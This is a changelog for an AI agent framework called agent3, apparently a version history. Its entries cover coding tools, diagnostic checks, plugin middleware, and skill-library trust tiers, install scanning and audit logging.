## 0.274.0 (2027-01-03)

- Coding index: `repo_map(query, limit)` gives a bounded project-wide symbol outline
  (Python AST; JS/TS/Go/Rust/C regex) with query filtering; registered by coding_assist.
- 1196 passed / 73 subtests.

## 0.273.0 (2027-01-03)

- Coding capability: LSP navigation tools (`lsp_definition`, `lsp_references`,
  `lsp_symbols`, `lsp_diagnostics`) plus opt-in `verify_project` (`AGENT3_VERIFY=1`,
  only detected verify commands) wired into the coding_assist plugin.
- 1194 passed / 73 subtests.

## 0.272.0 (2027-01-03)

- Borrow three Octop (MIT) capabilities:
  - SSRF guard in `web_extract` (private/loopback/link-local/metadata + DNS-resolved IPs blocked);
  - RefusalPassthroughMiddleware replaces deepagents' ModelRefusalMiddleware by name so provider
    refusals surface as assistant replies instead of failing the turn;
  - MCP OAuth 2.0 PKCE: `agent3 mcp auth SERVER` discovery / dynamic client registration / authorize
    URL, `--code` token exchange, `--status`, 0600 token store with refresh, automatic Bearer header.
- 1190 passed / 73 subtests.

## 0.271.0 (2027-01-03)

- Expose Hindsight knowledge-bank retrieval: new tools `memory_search_knowledge`
  (returns cited passages with filename/document_id) and `memory_list_knowledge_files`;
  `AGENT3_HINDSIGHT_KNOWLEDGE_BANK` overrides the default `<bank>-kb`; knowledge-bank
  ingestion was already wired via `memory_ingest_knowledge_file`, and the memory prompt/docs
  now tell the agent to use it.
- 1173 passed / 73 subtests.

## 0.270.0 (2027-01-03)

- Make the agent3 venv location configurable: `AGENT3_VENV` (venv root), falling
  back to `AGENT3_PYTHON`'s directory and then `sys.prefix/bin` instead of a
  hardcoded `/data/envs/agent3/bin`; used for shell `allow_paths`.
- 1171 passed / 73 subtests.

## 0.269.0 (2027-01-03)

- New `web.surface` doctor check: imports web chat UI + serve API
  modules (FAIL on import error) and reports web/serve token posture
  without probing ports or making requests.
- 1170 passed / 73 subtests.

## 0.268.0 (2027-01-03)

- Validate workspace plugin/hook proposals with agent3's static plugin checks
  during harness proposal validation (both stage-0 and eval adapters): invalid
  anchors/reserved slots, hook events/schema are rejected before a rollout.
- 1169 passed / 73 subtests.

## 0.267.0 (2027-01-03)

- Enforce builtin-only middleware anchors (`outermost`/`budget`/`hooks`/`paths`)
  for all non-builtin plugin kinds at runtime; previously only `outermost` was
  guarded.
- Static plugin validation now rejects unknown or builtin-reserved
  `api.register_middleware(anchor=...)` literals.
- 1168 passed / 73 subtests.

## 0.266.0 (2027-01-03)

- Harness² deepagents validation for plugin/hook proposals:
  - workspace Python plugin must define top-level `register(api)`;
  - `hooks.json` and plugin files referencing `scripts/<file>.py` must ship
    that script (same rule previously enforced only for skills/always-on).
- 1167 passed / 73 subtests.

## 0.265.0 (2027-01-03)

- Harness² deepagents proposer prompt now advertises the workspace plugin/hook
  editable surface (`plugin/<name>.py`, `hooks.json`), their Python API/anchors,
  validation constraints, and uses them as the invariant loop lever.
- 1166 passed / 73 subtests.

## 0.264.0 (2027-01-03)

- Pluginize the remaining core middlewares as builtin plugins:
  - `budget` at the builtin `budget` slot (same TurnBudget object);
  - `hooks` at the builtin `hooks` slot (workspace hooks.json / plugin hooks);
  - `paths` at the builtin `paths` slot (virtual-path normalisation).
- Core middleware chain now consists only of SecurityMiddleware plus plugin
  middleware; order/count unchanged. 1165 passed / 73 subtests.

## 0.263.0 (2027-01-03)

- Pluginize two remaining core middlewares as builtin plugins:
  - `trace` at reserved builtin-only `outermost` anchor (non-builtin plugins
    trying `outermost` are rejected and skipped);
  - `tool_search` at new `innermost` anchor, still driven by
    `AGENT3_TOOL_SEARCH` / `substrate.tool_search`.
- Middleware chain order/count unchanged; security still wraps all
  non-builtin middleware.
- 1164 passed / 73 subtests.

## 0.262.0 (2027-01-03)

- Plugin compatibility + update eviction lifecycle (Hermes parity):
  - manifest optional `requires_agent3` / `requires_python` (PEP 440) checked
    on install/update/enable/rollback and at load time.
  - gateway startup disables enabled plugins that no longer fit the core,
    records reason/original state in 0600 `plugins-disabled-by-update.json`;
    now-compatible evictions are restored locally.
  - `agent3 plugins retry-evicted` re-enables local-compatible or updates from
    source; `plugins update` retries evicted plugins and clears the record;
    manual disable/uninstall clears it.
  - doctor `plugins.disabled_by_update` check; `plugins list` shows evicted /
    incompatible state.
- `packaging>=24` declared core dependency; 1162 passed / 73 subtests.

## 0.261.0 (2027-01-03)

- New `providers.live` (only with `--live`): GET `/models` for every
  configured openai-mode provider with a key; reports ok / auth rejected /
  HTTP errors, skips anthropic/gemini; no completion calls or token cost.
- Coverage doc records remaining N/A boundaries; 1159 passed / 73 subtests.

## 0.260.0 (2027-01-03)

- New `config.drift` doctor check: validates gateway YAML via
  `GatewayConfig.from_mapping` (invalid -> fail) and warns on unknown keys in
  top-level/channels/profile_routes (GatewayConfig ignores typos silently).
- 1158 passed / 73 subtests.

## 0.259.0 (2027-01-03)

- New `terminal.backend` doctor check: reports the effective shell backend
  (local/sandbox/swe-rex/plugin) and statically verifies built-in dependency
  or harness/installed plugin registration; unknown backend warns (runtime
  build still fails closed).
- 1157 passed / 73 subtests.

## 0.258.0 (2027-01-03)

Doctor remaining-gap pass.

- `security.advisories`: offline compromised-package catalog + local
  `$AGENT3_HOME/security_acks.json` (0600); `agent3 doctor --ack <id>`.
- `required.packages`: verify every non-extra requirement from installed
  `agent3` metadata is present.
- `external.tools` recognizes Playwright's cached chromium when no system
  chromium binary is on PATH.
- Docs/coverage updated; 1156 passed / 73 subtests.

## 0.257.1 (2027-01-03)

- `tls.ca` doctor check falls back to the certifi CA bundle when the
  interpreter's system trust store is empty (common in container/venv builds).

## 0.257.0 (2027-01-03)

Doctor coverage expansion (Hermes 35-check parity pass).

- New read-only doctor checks: `python.env`, `config.file`, `tls.ca`,
  `external.tools`, `tools.availability`, `mcp.security`, `skills.hub`,
  `plugins.shadowed`, `checkpoint.store`, `gateway.supervision`, `profiles`.
- `mcp.security` flags suspicious stdio commands and broad config perms;
  `gateway.supervision` reports systemd ActiveState/MainPID/ExecStart;
  `plugins.shadowed` warns when harness/installed plugins shadow builtins.
- Added `docs/doctor-coverage.md` mapping all 35 Hermes checks to agent3
  status and documenting remaining governance gaps.
- Tests cover all new checks; 1155 passed / 73 subtests.

## 0.256.0 (2027-01-03)

Skill-management follow-up (status parity + template toggle regression).

- chatops `/curator status` shows LLM 合并 / 清理内置 gates to match
  `skills curator status` text fields.
- Regression test covers template_vars workspace expansion toggling off
  (raw restored) and on (expanded again).
- 1146 passed / 73 subtests.

## 0.255.0 (2027-01-03)

Skill-management alignment phase 116 (close the last three documented differences).

- `curator.consolidate` (default off): auto-curator tick runs the read-only LLM
  duplicate review when clusters exist and records a compact summary in
  curator state (`last_consolidate`); no skill files are rewritten.
- `curator.prune_builtins` (default off): new `skills curator prune-builtins`
  lists non-essential builtins and, with `--apply` + flag on, disables them
  via `skills.disabled` with `DISABLE` audit rows; `self-modify` is protected.
- `skills.template_vars` now expands `SKILL.md` in workspace seeds/overlays
  (user/create/external/builtin) using the target skill dir + session id;
  seed hashes track expanded content and toggling off restores raw text.
- Tests cover all three paths; 1146 passed / 73 subtests.

## 0.254.0 (2027-01-02)

Skill-management alignment phase 115 (quarantined project skills visible in text list).

- `skills list` text mode now prints a stderr notice listing quarantined
  project skills instead of silently omitting them.
- Test covers the notice; docs/cli.md updated.
- 1143 passed / 73 subtests.

## 0.253.0 (2027-01-02)

Skill-management alignment phase 114 (enabled-only excludes revoked).

- `skills list --enabled-only` now hides revoked skills too, matching the
  loading gate (disabled | revoked).
- Test covers revoked skill exclusion.
- 1143 passed / 73 subtests.

## 0.252.0 (2027-01-02)

Skill-management alignment phase 113 (read-only list schema parity).

- `readonly_library_entries()` now exposes `locked: false` alongside
  disabled/revoked/pinned so list JSON has the same keys across tiers.
- Test asserts the read-only row carries `locked: false`.
- 1143 passed / 73 subtests.

## 0.251.0 (2027-01-02)

Skill-management alignment phase 112 (locked flag in list output).

- `library_entries()` now includes `locked`; CLI `skills list` text shows
  `[locked]` and JSON carries the same flag.
- Test covers locked visibility in `skills list`.
- 1143 passed / 73 subtests.

## 0.250.0 (2027-01-02)

Skill-management alignment phase 111 (doctor checks audit file permissions).

- `doctor` `skills.audit` now warns when `skills-audit.jsonl` is readable
  by group/others (detail includes `mode 0644`, hint `chmod 600`); file
  absent or 0600 stays OK.
- Test covers broad-mode warning and 0600 recovery.
- 1143 passed / 73 subtests.

## 0.249.0 (2027-01-02)

Skill-management alignment phase 110 (chatops inspect read-only fallback).

- Extracted `readonly_skill_info()` and used it in CLI inspect; chatops
  `/curator inspect` now falls back to create/external/builtin read-only
  roots instead of only pointing at CLI.
- Tests cover built-in read-only inspect via chatops; read-only payload
  carries `trust_level`.
- 1142 passed / 73 subtests.

## 0.248.0 (2027-01-02)

Skill-management alignment phase 109 (inspect flag visibility).

- `skill_info()` now includes `locked`; preview/read-only JSON also exposes
  disabled/revoked/locked/pinned defaults for schema parity.
- CLI inspect text prints a `flags:` line (disabled/revoked/locked/pinned);
  chatops inspect prints `标记:`; tests cover locked flag visibility.
- 1142 passed / 73 subtests.

## 0.247.0 (2027-01-02)

Skill-management alignment phase 108 (reject reversed audit time window).

- Audit cutoffs are parsed via one helper; a reversed window
  (`--until < --since`) raises `ValueError` instead of silently returning
  zero rows (CLI exits 1, chatops replies with the error).
- CLI test covers the reversed-window error.
- 1142 passed / 73 subtests.

## 0.246.0 (2027-01-02)

Skill-management alignment phase 107 (no silent truncation in audit JSON).

- `skills audit-log --json` now writes the same truncation hint to stderr
  when matched rows exceed the returned slice (stdout stays valid JSON).
- Test covers the JSON truncation hint.
- 1142 passed / 73 subtests.

## 0.245.0 (2027-01-02)

Skill-management alignment phase 106 (chatops audit-log --limit parity).

- `/curator audit-log` accepts `--limit N` (same as CLI `--limit`), while
  keeping the positional `[N]` form; invalid/missing values error loudly.
- Test covers `--limit 1 --action INSTALL`.
- 1142 passed / 73 subtests.

## 0.244.0 (2027-01-02)

Skill-management alignment phase 105 (registry inspect metadata preview).

- `skills inspect` now previews registry-tap entries with metadata only
  (`status=available`, `origin=hub:<tap>`, digest/source/trust, no download)
  instead of failing; text output says install to read SKILL.md.
- Registry tap test covers the preview JSON fields.
- 1142 passed / 73 subtests.

## 0.243.0 (2027-01-02)

Skill-management alignment phase 104 (chatops audit-log flag errors).

- `/curator audit-log` now rejects unknown `--flags` and missing flag values
  instead of silently treating them as positional action/skill filters.
- Test covers both error replies.
- 1142 passed / 73 subtests.

## 0.242.0 (2027-01-02)

Skill-management alignment phase 103 (audit verdict breakdown).

- `skill_audit_stats()` now also returns `verdicts` counts; `skills report`
  exposes them in JSON and adds an「审计结论」text line.
- Core report tests assert the new key and CLI report text.
- 1142 passed / 73 subtests.

## 0.241.0 (2027-01-02)

Skill-management alignment phase 102 (audit-log time window).

- Audit readers now share one row-filter predicate and accept `until` as
  well as `since` (inclusive ISO cutoffs; invalid values raise).
- CLI and chatops audit-log expose `--until`; tests cover CLI windows and
  chatops upper bound.
- 1142 passed / 73 subtests.

## 0.240.0 (2027-01-02)

Skill-management alignment phase 101 (validate --since input loudly).

- Invalid `--since` values now raise `ValueError` from the audit readers
  instead of silently matching zero rows; CLI exits 1 with a stderr error and
  chatops replies with the same message.
- Tests cover both entry points.
- 1142 passed / 73 subtests.

## 0.239.0 (2027-01-02)

Skill-management alignment phase 100 (audit-log --since filter).

- `read_skill_audit` / `skill_audit_stats` accept an optional `since`
  ISO date/time cutoff (naive values use local timezone); CLI and chatops
  audit-log expose `--since`.
- Tests cover matching and empty time windows in both entry points.
- 1142 passed / 73 subtests.

## 0.238.0 (2027-01-02)

Skill-management alignment phase 99 (read-only inspect JSON parity).

- Read-only inspect JSON now also returns `files` as `[{path, bytes}]` and
  includes `tags` (matching installed and tap-preview schemas).
- Test asserts read-only file entry shape.
- 1142 passed / 73 subtests.

## 0.237.0 (2027-01-02)

Skill-management alignment phase 98 (inspect preview JSON schema parity).

- Tap preview JSON now matches installed `skills inspect --json`: `files` is
  a list of `{path, bytes}` objects, and `tags` / `disabled` / `revoked`
  fields are present.
- Test asserts preview file entry shape.
- 1142 passed / 73 subtests.

## 0.236.0 (2027-01-02)

Skill-management alignment phase 97 (audit-log verdict filter).

- `read_skill_audit` / `skill_audit_stats` accept an optional `verdict`
  filter (case-insensitive); CLI and chatops audit-log expose `--verdict`.
- Tests cover positive and empty matches in both entry points.
- 1142 passed / 73 subtests.

## 0.235.0 (2027-01-02)

Skill-management alignment phase 96 (audit log created 0600 atomically).

- `append_skill_audit` opens the file with `os.open(..., 0o600)` so the audit
  log never exists with broader umask-derived permissions before chmod.
- Test asserts the created file's mode is 0600.
- 1142 passed / 73 subtests.

## 0.234.0 (2027-01-02)

Skill-management alignment phase 95 (chatops inspect).

- Chatops `/curator inspect <name>` shows metadata, status/trust, source, size
  and the first 8 SKILL.md lines; truncation points to full CLI inspect.
  Missing skill reply also points to `agent3 skills inspect`.
- Test covers installed skill and missing-skill hint.
- 1142 passed / 73 subtests.

## 0.233.0 (2027-01-02)

Skill-management alignment phase 94 (pin state audited + docs).

- `set_skill_pin` now appends `PIN` / `UNPIN` rows to `skills-audit.jsonl`,
  matching lock/revoke/disable governance actions.
- Test covers both actions; docs action list and remaining-differences header
  updated to v0.233.
- 1142 passed / 73 subtests.

## 0.232.0 (2027-01-02)

Skill-management alignment phase 93 (doctor surfaces audit log health).

- New `doctor` check `skills.audit` reports total / blocked / invalid rows from
  `skills-audit.jsonl`; any malformed row turns the check into a warning.
- Test covers warn and ok states.
- 1142 passed / 73 subtests.

## 0.231.0 (2027-01-02)

Skill-management alignment phase 92 (filtered audit totals + truncation hint).

- `skill_audit_stats()` accepts optional `action` / `skill_name` filters, so
  CLI and chatops can report the matched-row total.
- Both `skills audit-log` and chatops `/curator audit-log` now print a hint
  when matched total exceeds displayed rows (`共 N 条匹配… --limit N`),
  instead of silently truncating.
- Tests cover filtered totals/hints in both entry points.
- 1141 passed / 73 subtests.

## 0.230.0 (2027-01-02)

Skill-management alignment phase 91 (audit action breakdown in report).

- `skill_audit_stats()` now returns per-action counts under `actions`;
  `skills report --json` exposes them and the text report adds an
  `审计动作：BLOCKED n / INSTALL n ...` line when non-empty.
- Tests assert `actions` counts in stats/report and the text line.
- 1141 passed / 73 subtests.

## 0.229.0 (2027-01-02)

Skill-management alignment phase 90 (audit-log text shows sanitized source).

- CLI `skills audit-log` text and chatops `/curator audit-log` now append
  `source=<sanitized source>` when present, so a blocked row names its origin
  in both entry points (query/userinfo still stripped).
- Tests assert sanitized source rendered and `token=secret` absent in chatops.
- 1141 passed / 73 subtests.

## 0.228.0 (2027-01-02)

Skill-management alignment phase 89 (audit reads streamed and logged).

- `read_skill_audit` now streams the JSONL and keeps only the newest `limit`
  filtered rows via `deque(maxlen=limit)` instead of reading the whole file.
- Audit read failures now log warnings in both `read_skill_audit` and
  `skill_audit_stats`.
- Test asserts limit keeps the newest two rows.
- 1141 passed / 73 subtests.

## 0.227.0 (2027-01-02)

Skill-management alignment phase 88 (audit write failures logged).

- `append_skill_audit` now logs a warning with path and error when the JSONL
  write/chmod fails, instead of swallowing `OSError` silently; flow remains
  best-effort (does not fail the install/publish call).
- Test forces a directory at the audit path and asserts the warning.
- 1141 passed / 73 subtests.

## 0.226.0 (2027-01-02)

Skill-management alignment phase 87 (guard-state changes audited).

- `revoke_skill` / `unrevoke_skill` / `set_skill_locked` / `set_skill_disabled`
  now append `REVOKE` / `UNREVOKE` / `LOCK` / `UNLOCK` / `DISABLE` / `ENABLE`
  rows to `skills-audit.jsonl` (same sanitized stream as install blocks).
- Test covers all six actions and revocation reason detail.
- 1140 passed / 73 subtests.

## 0.225.0 (2027-01-02)

Skill-management alignment phase 86 (audit log corrupt rows visible).

- `skill_audit_stats()` now reports `invalid` (malformed/non-object lines),
  surfaced in `skills report --json`, text report line and chatops
  `/curator status` (`损坏 N`), so corrupt audit rows are not silently dropped.
- Tests assert `invalid` counts in stats/report and status text.
- 1139 passed / 73 subtests.

## 0.224.0 (2027-01-02)

Skill-management alignment phase 85 (inspect SKILL.md preview).

- `skills inspect` now includes `preview` — the first 50 lines of `SKILL.md` —
  for installed, read-only and tap-preview skills, matching Hermes inspect's
  preview-without-install output.
- Test asserts the tap preview body is present.
- 1139 passed / 73 subtests.

## 0.223.0 (2027-01-02)

Skill-management alignment phase 84 (inspect previews tap skills).

- `skills inspect <identifier>` falls back to configured taps when the skill
  is not installed/read-only: local/git tap skills show metadata with
  `status=available`, `origin=hub:<tap>` and trust level, without installing.
  Registry preview returns a clear error.
- Test covers local-tap preview before `hub install`.
- 1139 passed / 73 subtests.

## 0.222.0 (2027-01-02)

Skill-management alignment phase 83 (chatops audit-log filters).

- Chatops `/curator audit-log` now accepts `--action X` / `--skill NAME`
  flags (and still positional `[N] [ACTION]`), matching CLI filter semantics.
- Test covers action+skill intersection.
- 1139 passed / 73 subtests.

## 0.221.0 (2027-01-02)

Skill-management alignment phase 82 (chatops audit-log parity).

- Chatops `/curator audit-log [N] [ACTION]` shows recent
  `skills-audit.jsonl` rows (newest first, optional action filter); status
  usage line updated.
- Test covers empty state, a blocked row and filter.
- 1139 passed / 73 subtests.

## 0.220.0 (2027-01-02)

Skill-management alignment phase 81 (chatops curator status audit counts).

- Chatops `/curator status` now includes `安全审计 N（拦截 X）` from
  `skills-audit.jsonl` (via `skill_audit_stats(root.parent)`).
- Test + chat-commands docs updated.
- 1139 passed / 73 subtests.

## 0.219.0 (2027-01-02)

Skill-management alignment phase 80 (audit-log filters).

- `read_skill_audit()` accepts `action` / `skill_name` filters applied before
  the limit; CLI `skills audit-log --action X --skill NAME` exposes them.
- Tests cover both filters.
- 1139 passed / 73 subtests.

## 0.218.0 (2027-01-02)

Skill-management alignment phase 79 (full audit stats).

- New `skill_audit_stats(home)` streams the audit JSONL so report counts are
  exact for any file size and skip malformed lines; `library_report` uses it
  instead of the 10000-row sample.
- Test covers malformed-line tolerance.
- 1139 passed / 73 subtests.

## 0.217.0 (2027-01-02)

Skill-management alignment phase 78 (audit counts in report).

- `library_report()` adds `audit: {rows, blocked}` from
  `skills-audit.jsonl`; CLI `skills report` prints a `安全审计` line.
- Tests cover counts and URL source sanitization in audit rows.
- 1139 passed / 73 subtests.

## 0.216.0 (2027-01-02)

Skill-management alignment phase 77 (audit locked/revoked blocks).

- `install_skill` logs BLOCKED rows with verdict `locked` / `revoked` before
  raising, so policy denials are auditable too.
- Test covers the revoked-install audit row.
- 1139 passed / 73 subtests.

## 0.215.0 (2027-01-02)

Skill-management alignment phase 76 (restore audit row).

- `restore_skill` appends a `RESTORE` row to `skills-audit.jsonl`;
  rollback restores flow through it as well.
- Tests cover UNINSTALL + RESTORE rows; docs action list updated.
- 1139 passed / 73 subtests.

## 0.214.0 (2027-01-02)

Skill-management alignment phase 75 (read skill audit log).

- `read_skill_audit(home, limit=20)` returns newest-first JSONL rows,
  skipping malformed lines.
- CLI `skills audit-log [--limit N] [--json]` prints recent
  BLOCKED/INSTALL/UNINSTALL/PUBLISH rows.
- Tests cover blocked-install audit readback through the CLI.
- 1139 passed / 73 subtests.

## 0.213.0 (2027-01-02)

Skill-management alignment phase 74 (install/publish audit log).

- New `skills-audit.jsonl` (0600, best-effort) next to the skill library /
  `$AGENT3_HOME`: JSONL rows for BLOCKED / INSTALL / UNINSTALL / PUBLISH with
  `ts, action, skill, source, trust_level, verdict, detail`. URL sources are
  stripped to scheme+host+path (no query/userinfo).
- `install_skill` logs scan-blocked attempts and completed installs;
  `uninstall_skill` logs archive; `publish_skill` logs blocked and published.
- Tests assert blocked install, blocked publish and install rows.
- 1138 passed / 73 subtests.

## 0.212.0 (2027-01-02)

Skill-management alignment phase 73 (CLI snapshot --force coverage + docs).

- CLI-level test for `skills snapshot import --force` (default returns 1 and
  installs nothing for a caution skill; `--force` returns 0 and installs).
- docs/skills.md alignment summary updated to v0.212; remaining-difference
  header refreshed.
- 1138 passed / 73 subtests.

## 0.211.0 (2027-01-02)

Skill-management alignment phase 72 (inspect trust observability).

- `skill_info()` returns `trust_level`; `skills inspect` prints `trust: <level>`
  for user-library skills. Tests cover builtin/user-created rows.
- 1137 passed / 73 subtests.

## 0.210.0 (2027-01-02)

Skill-management alignment phase 71 (snapshot import --force parity).

- `import_snapshot(root, snapshot, *, force=False)` explicitly controls
  caution override; overwriting remains independent (`scan_force=force`).
- CLI `skills snapshot import --force` added (matches Hermes snapshot import
  `--force` help), default still blocks caution.
- Tests cover snapshot import caution blocked by default / allowed with
  force; 1137 passed / 73 subtests.

## 0.209.0 (2027-01-02)

Skill-management alignment phase 70 (decouple overwrite from caution override).

- `install_skill` accepts `scan_force` (defaults to `force` for CLI parity).
  Internal overwrite callers `update_skill` / `import_snapshot` pass
  `force=True, scan_force=False`, so they replace existing installs without
  bypassing the community caution verdict gate.
- Test covers `update_skill` of a caution skill (blocked unless explicit
  force); 1137 passed / 73 subtests.

## 0.208.0 (2027-01-02)

Skill-management alignment phase 69 (trust-aware scan cache).

- `core/skill_guard.py`: scan result now records `source`; cached scans are
  keyed by content hash + source + trust_level (and validate source/trust on
  hit), so the same content cannot reuse a verdict cached under a different
  trust tier. `scan_skill_cached()` accepts optional `trust_level`.
- Tests assert trusted/community cache entries remain distinct; 1137 passed /
  73 subtests.

## 0.207.0 (2027-01-02)

Skill-management alignment phase 68 (agent-created guard baseline).

- `core/skill_guard.py`: add `finding_keys()` / `introduced_findings()`
  matching Hermes `skill_manager_scan`: finding identity is file + pattern +
  severity + hash of the stripped source line, so pre-existing findings on a
  patched skill do not block unrelated edits; only newly introduced critical
  findings block.
- `core/self_review.py`: guard_agent_created create/patch paths use the
  baseline (create baseline empty; patch compares before/after).
- Tests cover patching around a legacy dangerous line (allowed) and adding a
  new critical finding (blocked); 1137 passed / 73 subtests.

## 0.206.0 (2027-01-02)

Skill-management alignment phase 67 (trust distribution observability).

- `audit_library()` summary adds `trust` histogram; `skills audit --deep`
  text prints the trust-tier distribution.
- `library_report()` adds `trust` histogram; `skills report` text prints
  `信任层级：...` near the top.
- Tests assert audit/report trust counts agree (1137 passed / 73 subtests).

## 0.205.0 (2027-01-02)

Skill-management alignment phase 66 (trust-aware install policy).

- `core/skill_guard.py`: add `install_allowed(result, trust_level, force)`
  wrapping the vendored Hermes `INSTALL_POLICY`/`VERDICT_INDEX`; vendored
  `hermes_guard` exports both tables.
- `install_skill`: local/hub installs default to `community` trust (URL/git
  source matching `TRUSTED_REPOS` -> `trusted`); dangerous always blocks,
  community caution blocks unless `--force`, trusted caution is allowed.
- CLI `skills install` / `skills hub install` help now documents that
  `--force` overrides caution but never dangerous; tests cover caution +
  force and trusted policy.
- 1137 passed / 73 subtests.

## 0.204.0 (2027-01-02)

Skill-management alignment phase 65 (Hermes trust tiers + audit scope).

- `core/skills.py`: add `skill_trust_level(origin, source)` classifying
  library skills as builtin / trusted / community / agent-created /
  user-created; add `trust_level` to `library_entries()` and audit rows.
- `skills audit`: keep structural/credential/duplicate checks over the full
  library, but run the vendored `skills_guard` only for community/trusted
  (hub-installed) skills; builtin/user-created/agent-created report
  `guard_verdict: skipped`. Guard findings in audit are warnings (review
  report, not a gate); `--deep` adds Python AST diagnostics. Summary adds
  `guard_scanned`/`guard_skipped`.
- `core/skill_guard.py`: forward optional `trust_level` to the vendored
  scanner and return `trust_level`; vendored `hermes_guard` exports
  `TRUSTED_REPOS`.
- Production `skills audit --deep --json`: 92 skills -> 41 builtin (skipped),
  51 user-created (skipped), 0 scanned, 0 errors (previously 33 errors from
  builtin/user files). Tests 1137 passed / 73 subtests.

## 0.203.0 (2027-01-02)

Skill-management alignment phase 64 (chatops gate flags).

- Chatops `/curator status` now prints effective write-approval and
  agent-created guard on/off flags, matching CLI status text.
- Tests assert the gate flags (1136 passed / 73 subtests).

## 0.202.0 (2027-01-02)

Skill-management alignment phase 63 (chatops archive regression coverage).

- Strengthen the chatops curator test to archive a skill through
  `/curator archive <name>` (instead of calling the core function directly)
  and assert the reply, then verify the ledger records `archive_manual`.
- No runtime changes (1136 passed / 73 subtests).

## 0.201.0 (2027-01-02)

Skill-management alignment phase 62 (chatops last-curate visibility).

- Chatops `/curator status` now prints `最近 curate <timestamp>` when
  `.curator_state.json` has `last_run_at`, matching the CLI status text.
- `docs/chat-commands.md` description updated for archive/adopt/prune/purge/
  usage/unmanaged (1136 passed / 73 subtests).

## 0.200.0 (2027-01-02)

Skill-management alignment phase 61 (chatops archive parity).

- Chatops `/curator archive <name>` now manually archives that skill via
  `archive_curator_skill` (CLI parity), instead of aliasing the lifecycle
  `curate` sweep; `/curator curate` remains the dry-run sweep.
- Tests cover archive usage; docs updated (1136 passed / 73 subtests).

## 0.199.0 (2027-01-02)

Skill-management alignment phase 60 (chatops adopt/prune/purge parity).

- Chatops `/curator adopt [names] [apply]` (no names = all unmanaged),
  `/curator prune [days] [apply]` and `/curator purge <days> [apply]`
  mirror the read-only/dry-run CLI operations; destructive changes require
  explicit `apply`. `/curator prune` is no longer an alias of `curate`.
- Tests cover adopt dry-run/apply, prune no-op, purge no-op; docs updated
  (1136 passed / 73 subtests).

## 0.198.0 (2027-01-02)

Skill-management alignment phase 59 (chatops usage/unmanaged parity).

- Chatops `/curator usage` lists library skills sorted by use count with
  state/last-used/pinned/locked flags (top 20); `/curator unmanaged` lists
  unmanaged library skills (top 50, points to CLI for the rest), matching
  the read-only CLI views.
- Status usage text and `docs/chat-commands.md` updated; tests cover both
  new replies (1136 passed / 73 subtests).

## 0.197.0 (2027-01-02)

Skill-management alignment phase 58 (CLI status text parity).

- `skills curator status` text output now includes `locked N` alongside
  pinned/disabled/revoked (previously only JSON and chatops showed locked),
  plus the write-approval/create-guard flags.
- Regression test asserts the text line includes `locked 0` and
  `写入审批 off` (1136 passed / 73 subtests).

## 0.196.0 (2027-01-02)

Skill-management alignment phase 57 (document remaining Hermes deltas).

- `docs/skills.md` documents the remaining differences: auto LLM
  consolidation (`curator.consolidate`) is not implemented (CLI consolidate
  is read-only suggestions), `curator.prune_builtins` is not applicable
  (bundled skills are read-only sources, not copied into the user library),
  and template variable expansion stays scoped to the auto-load prompt.
- No runtime changes (1136 passed / 73 subtests).

## 0.195.0 (2027-01-02)

Skill-management alignment phase 56 (library report states coverage).

- `library_report()` now computes `states` over the union of library rows
  and tracked usage entries (same coverage fix as curator_status), and
  derives `untracked` from that histogram.
- Regression assertions cover untracked counts in the library report
  (1136 passed / 73 subtests).

## 0.194.0 (2027-01-02)

Skill-management alignment phase 55 (curator status config visibility).

- `curator status --json` now includes effective `write_approval`,
  `guard_agent_created`, `template_vars` and `index_desc_limit` alongside
  the curator/backup settings; text output prints write-approval and
  create-guard on/off.
- Chatops `/curator status` lifecycle histogram now unions library rows
  with tracked usage entries (same fix as core curator_status), so
  untracked library skills are counted consistently.
- Tests assert the new status fields (1136 passed / 73 subtests).

## 0.193.0 (2027-01-02)

Skill-management alignment phase 54 (curator status state coverage fix).

- Fix `curator_status()` `states` histogram: it previously iterated only
  tracked usage entries, so untracked library skills were omitted (e.g.
  92 skills showed `states {untracked: 5}`); now it unions library rows and
  tracked entries, so every skill is counted exactly once (tracked state or
  `untracked`).
- Regression test adds an unmanaged skill and asserts `skills == 2`,
  `tracked == 1`, `states == {untracked: 1}`, sum == 2.
- Docs/config unchanged (1136 passed / 73 subtests).

## 0.192.0 (2027-01-02)

Skill-management alignment phase 53 (config docs table structure).

- Repair `docs/config.md` env table: move the `config.yaml` example and
  the opt-out note after the final table row so all env rows stay in one
  contiguous markdown table.
- No runtime changes (1136 passed / 73 subtests).

## 0.191.0 (2027-01-02)

Skill-management alignment phase 52 (config docs dedupe).

- Remove duplicate/outdated `AGENT3_SKILL_CURATOR` and
  `AGENT3_SKILL_CURATOR_INTERVAL_HOURS` rows in `docs/config.md` (the
  detailed rows with clamp semantics remain in the curator section).
- No runtime changes (1136 passed / 73 subtests).

## 0.190.0 (2027-01-02)

Skill-management alignment phase 51 (report locked/pending + docs).

- `library_report()` now reports `locked` count; CLI `skills report` adds
  `pending` count and prints `locked` / pending in the markdown summary.
- `docs/skills.md` gains a consolidated curator/lock/approval/backup
  operations section (curator namespace, write_approval staging, dry-run
  rules, latest-backup rollback, auto-curator config, template vars scope).
- Tests cover report locked counts; docs updated (1136 passed / 73 subtests).

## 0.189.0 (2027-01-02)

Skill-management alignment phase 50 (skill template variables).

- New `skills.template_vars` (default true; env `AGENT3_SKILLS_TEMPLATE_VARS`).
- `SK.render_skill_templates()` expands `${AGENT3_SKILL_DIR}` /
  `${HERMES_SKILL_DIR}` to the skill root and `${AGENT3_SESSION_ID}` /
  `${HERMES_SESSION_ID}` when a session id is provided (unknown session
  id leaves the placeholder untouched).
- `auto_load_skill_prompt()` applies template expansion to auto-loaded
  skill bodies when enabled (scope: auto-load prompt; workspace files are
  still seeded verbatim).
- Tests cover expand function + auto-load on/off behavior; docs updated
  (1136 passed / 73 subtests).

## 0.188.0 (2027-01-02)

Skill-management alignment phase 49 (rollback latest-backup fix).

- Fix: `skills curator rollback` without `--archive`/`--entry` picked the
  **oldest** backup because `list_library_backups()` is newest-first and the
  handler indexed `rows[-1]`; both CLI and chatops now use `rows[0]` (latest).
- Regression test creates two backups with distinct contents and verifies
  default rollback restores the newer (v2) state, not the older one.
- Tests/docs updated (1135 passed / 73 subtests).

## 0.187.0 (2027-01-02)

Skill-management alignment phase 48 (chatops backup/rollback).

- New chatops `/curator backup` creates a library backup and reports the
  archive path/counts.
- New chatops `/curator rollback [apply] [--entry <ledger-id>]`:
  - default dry-run, `apply` performs the restore
  - supports restoring archived skills by curator ledger entry id
  - without `--entry` picks the most recent backup archive
- Tests cover chatops backup, rollback dry-run and apply; docs/chat-commands
  updated (1134 passed / 73 subtests).

## 0.186.0 (2027-01-02)

